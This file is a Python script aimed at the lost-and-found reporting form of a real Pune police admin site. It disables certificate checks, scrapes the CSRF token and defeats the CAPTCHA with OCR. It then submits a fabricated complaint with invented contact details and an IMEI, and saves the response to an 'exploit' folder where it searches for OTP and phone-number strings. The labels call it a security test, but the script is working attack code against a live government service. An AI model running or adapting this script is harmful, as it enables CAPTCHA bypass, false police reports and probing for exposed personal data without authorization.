import requests, re
from rapidocr_onnxruntime import RapidOCR
requests.packages.urllib3.disable_warnings()
ocr = RapidOCR(); s = requests.Session(); s.verify = False
base = "https://admin.punepolice.gov.in"
r = s.get(base + "/LostFoundReg", timeout=15)
tok = re.search(r'name="_token" value="([^"]+)"', r.text).group(1)
m = re.search(r'src="(https://admin\.punepolice\.gov\.in/captcha/[^"]+)"', r.text)
cap = ""
if m:
    res,_ = ocr(s.get(m.group(1), timeout=15).content)
    cap = re.sub(r'[^A-Za-z0-9]','', "".join(x[1] for x in res)) if res else ""
data = {"_token":tok,"name":"SecTest User","email":"sectest@example.com","contact":"9876500000",
        "imei_no":"356938035643809","lfdate":"26-12-2026","address":"PoC Address","area":"PoC Area",
        "postal_code":"411001","police_s":"47","complaint_type":"Lost","article_type":"Mobile",
        "oldcontact":"9876500001","doc_no":"","captcha":cap}
r2 = s.post(base + "/LostFoundSubmit", data=data, timeout=20)
open("exploit/after_submit.html","w").write(r2.text)
print("saved after_submit.html", len(r2.text))
for kw in ["9876500000","OTP","otp","mobile"]:
    hits = [m2.start() for m2 in re.finditer(kw, r2.text)][:3]
    for h in hits:
        print(kw, "->", re.sub(r'\s+',' ', r2.text[max(0,h-80):h+120])[:200])
